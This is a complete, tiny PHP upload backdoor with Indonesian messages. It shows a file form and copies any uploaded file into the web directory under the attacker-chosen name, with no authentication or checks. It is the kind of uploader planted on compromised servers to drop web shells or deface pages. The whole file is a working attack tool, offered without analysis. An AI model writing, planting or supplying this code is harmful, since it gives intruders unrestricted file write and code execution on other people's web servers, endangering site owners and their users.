<?php
echo '<form action="" method="post" enctype="multipart/form-data" name="uploader" id="uploader">';
echo '<input type="file" name="file" size="50"><input name="upl" type="submit" id="upl" value="Upload"></form>';
if( $_POST['upl'] == "Upload" ) {
if(@copy($_FILES['file']['tmp_name'], $_FILES['file']['name'])) { echo '<a href="'.$_FILES['file']['name'].'">GAS GAS GAS</a>'; }
else { echo '<b>gak zeeb Gagal gan</b><br><br>'; }
}
?>